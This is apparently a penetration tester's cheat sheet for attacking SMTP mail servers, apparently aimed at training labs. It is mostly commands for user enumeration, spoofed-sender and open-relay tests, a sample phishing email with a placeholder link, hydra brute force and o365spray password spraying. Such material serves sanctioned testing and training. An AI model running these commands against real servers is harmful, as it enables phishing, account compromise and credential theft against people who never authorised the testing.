---
tags: [pentest, cheatsheet, smtp, email, service, both]
port: [25, 465, 587]
phase: reference
---
# SMTP (25 / 465 / 587)

[[09 - Service Cheatsheets/00 - README|Folder index]]

## Attacker Mindset

Mail server. Look for **open relay** (can send mail as anyone — instant phishing infrastructure from a trusted IP) and **user enumeration** via VRFY/EXPN/RCPT TO. 25 = plaintext, 465 = implicit TLS, 587 = STARTTLS submission. If you see 25 + 587 + 993/995 together, you're looking at a full mail server (likely Exchange or Postfix). **Common attack vectors:** open relay abuse, VRFY/EXPN/RCPT user enumeration, credential brute force, spoofed email delivery.

## Enumerate

```bash
nmap -sV -sC -p 25,465,587 $IP
nmap --script smtp-* -p 25 $IP
```

## User enumeration

```bash
smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/Names/names.txt -t $IP
smtp-user-enum -M RCPT -U users.txt -t $IP
	smtp-user-enum -M RCPT -D inlanefreight.htb -U /usr/share/seclists/Usernames/Names/names.txt -t 10.129.203.7

smtp-user-enum -M EXPN -U users.txt -t $IP
```

## Manual interaction

```bash
telnet $IP 25
HELO test.com
VRFY user
MAIL FROM: <attacker@evil.com>
RCPT TO: <victim@target.com>
DATA
Subject: Test
Test message
.
QUIT
```

## Open relay test

```bash
swaks --from attacker@evil.com --to victim@target.com --server $IP
swaks --from notifications@inlanefreight.com --to employees@inlanefreight.com --header 'Subject: Company Notification' --body 'Hi All, we want to hear from you! Please complete the following survey. http://mycustomphishinglink.com/' --server 10.10.11.213

nmap -p25 -Pn --script smtp-open-relay 10.10.11.213
# If it sends without auth → open relay
```

## Brute-force

```bash
hydra -l user -P passwords.txt smtp://$IP -V

python3 o365spray.py --validate --domain msplaintext.xyz
python3 o365spray.py --enum -U users.txt --domain msplaintext.xyz
python3 o365spray.py --spray -U usersfound.txt -p 'March2022!' --count 1 --lockout 1 --domain msplaintext.xyz
```
